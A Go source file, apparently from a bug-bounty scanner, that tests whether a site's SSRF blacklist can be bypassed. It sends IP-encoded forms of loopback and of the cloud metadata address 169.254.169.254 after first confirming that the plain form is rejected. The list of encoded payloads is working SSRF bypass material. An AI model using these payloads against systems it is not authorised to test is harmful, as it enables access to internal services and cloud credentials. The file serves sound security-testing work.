// This file covers the IP-obfuscation blacklist-bypass technique real
// disclosed SSRF reports keep finding (e.g. Slack's HackerOne #386292:
// a blacklist checking 127.0.0.0/8 etc. missed the IPv6 "[::]"
// notation entirely, reaching any service bound to all interfaces).
// Proving this needs a real BEFORE/AFTER comparison, not a guess: first
// confirm the plain, obvious form of an internal target is actually
// being rejected by a filter (the response says so, in words), THEN
// confirm an encoded/obfuscated form of the exact same target is NOT
// rejected the same way. Skipping straight to "the encoded form
// returned 2xx" without that baseline would be indistinguishable from
// "there was never a filter at all" or "nothing is listening there
// either way" -- neither of which is a bypass finding.
package ssrf

import (
	"context"
	"fmt"
	"regexp"
	"strings"

	"bbtool/internal/httpcheck"
)

// filterRejectionRe matches common wording an application's own SSRF
// blacklist/allowlist uses to explain why it refused a target --
// deliberately generic (every framework phrases this differently) but
// specific enough that ordinary page content won't accidentally match.
var filterRejectionRe = regexp.MustCompile(`(?i)\b(blocked|not allowed|disallowed|forbidden host|invalid url|invalid host|blacklist|ssrf|internal ip|private ip|restricted address|not permitted|unsafe url)\b`)

// obfuscationTarget is one internal target and the differently-encoded
// forms attackers use to slip it past a naive string-matching filter.
type obfuscationTarget struct {
	label      string
	plain      string
	obfuscated []string
}

var obfuscationTargets = []obfuscationTarget{
	{
		label: "loopback (127.0.0.1)",
		plain: "http://127.0.0.1/",
		obfuscated: []string{
			"http://2130706433/",          // decimal
			"http://0177.0000.0000.0001/", // octal
			"http://0x7f000001/",          // hex (combined)
			"http://127.1/",               // shorthand
			"http://[::ffff:127.0.0.1]/",  // IPv6-mapped
			"http://[::1]/",               // IPv6 loopback
			"http://[::]/",                // the Slack #386292 bypass -- all-interfaces IPv6 wildcard
			"http://127.0.0.1.nip.io/",    // DNS rebinding-style resolver
		},
	},
	{
		label: "cloud metadata IP (169.254.169.254)",
		plain: "http://169.254.169.254/",
		obfuscated: []string{
			"http://2852039166/",               // decimal
			"http://0251.0376.0251.0376/",      // octal
			"http://0xa9fea9fe/",               // hex (combined)
			"http://[::ffff:169.254.169.254]/", // IPv6-mapped
		},
	},
}

// testBlacklistBypassParam confirms whether get's fetcher rejects the
// plain form of an internal target with wording that looks like a
// deliberate filter, then checks whether ANY differently-encoded form
// of that exact same target gets past it.
func testBlacklistBypassParam(ctx context.Context, paramName string, get func(string) (fetchResult, string, error)) *Finding {
	for _, target := range obfuscationTargets {
		if ctx.Err() != nil {
			return nil
		}
		plainRes, _, err := get(target.plain)
		if err != nil {
			continue // couldn't even establish a baseline for this target
		}
		if !looksLikeAppFilterRejection(plainRes) {
			continue // no evidence the APPLICATION itself has a filter here -- nothing to bypass
		}

		for _, variant := range target.obfuscated {
			if ctx.Err() != nil {
				return nil
			}
			res, testURL, err := get(variant)
			if err != nil || looksLikeFilterRejection(res) {
				continue
			}
			return &Finding{
				Title: "SSRF filter bypassed via IP-encoding trick in parameter " + paramName,
				// Exploited deliberately false -- the description below
				// says outright "verify manually whether the resulting
				// request actually reaches an internal service," which
				// Exploited:true would contradict. "Not rejected the same
				// way the plain form was" is real, solid evidence the
				// filter's specific rejection wording doesn't reappear,
				// but that's not automatically proof the request actually
				// reached anywhere -- it could just as easily fail
				// differently for an unrelated reason (a malformed-URL
				// parse error, say) with no real SSRF having occurred.
				// testInternalPortScanIfWarranted (portscan.go) is what
				// actually proves reachability, with its own
				// double-reproduced differential.
				Severity: SeverityHigh, Exploited: false,
				Description: fmt.Sprintf("Setting parameter %q to the plain form of %s (%s) was rejected with wording that "+
					"looks like a deliberate SSRF filter (%q). But the exact same target encoded differently (%s) was NOT "+
					"rejected the same way -- the filter is checking for a specific string shape, not the actual resolved "+
					"destination, and is bypassed by this encoding. Verify manually whether the resulting request actually "+
					"reaches an internal service (a listening port there would prove full impact).",
					paramName, target.label, target.plain, extractRejectionPhrase(plainRes.body), variant),
				Evidence: fmt.Sprintf("plain %s -> rejected (%q); encoded %s -> not rejected (status %d)", target.plain, extractRejectionPhrase(plainRes.body), variant, res.status),
				URL:      testURL, RawRequest: res.rawReq,
			}
		}
	}
	return nil
}

func looksLikeFilterRejection(res fetchResult) bool {
	if res.status >= 400 {
		return true
	}
	return filterRejectionRe.MatchString(res.body)
}

// looksLikeAppFilterRejection is looksLikeFilterRejection's stricter
// sibling, used ONLY to establish the plain-target baseline above ("is
// there a deliberate SSRF filter here at all"). A bare 4xx with no
// app-specific wording is exactly as likely to be a generic WAF/edge
// rule (a literal-string signature for a well-known internal IP like
// 169.254.169.254, matched regardless of what the APPLICATION itself
// would have done) as it is the app's own SSRF protection -- found live
// (raincards.xyz, 2026-10-19): the plain form was blocked by
// Cloudflare's own interstitial, no application ever reached, and the
// encoded form "bypassing" it proved nothing about any real app-level
// filter, which may never have existed at all. The obfuscated-variant
// check below intentionally keeps using the LOOSER
// looksLikeFilterRejection (any 4xx counts) -- there, "still rejected"
// by anything (WAF or app) is correctly "not bypassed" either way;
// only the baseline needs this stricter bar, since claiming a bypass
// means claiming the APP's own filter specifically was defeated.
func looksLikeAppFilterRejection(res fetchResult) bool {
	// Checked FIRST, unconditionally -- a WAF/edge interstitial's own
	// generic copy ("Sorry, you have been blocked") can easily contain
	// one of filterRejectionRe's own generic words ("blocked") without
	// being the application's own SSRF-specific rejection wording at
	// all, so the wording check below can't be trusted to exclude a
	// block page on its own; only checking blockpage-shape first does.
	if httpcheck.LooksLikeBlockPage(res.body) || httpcheck.LooksLikeClientRedirect(res.body) {
		return false
	}
	if filterRejectionRe.MatchString(res.body) {
		return true
	}
	return res.status >= 400
}

func extractRejectionPhrase(body string) string {
	m := filterRejectionRe.FindString(body)
	if m == "" {
		return "non-2xx status"
	}
	return strings.TrimSpace(m)
}
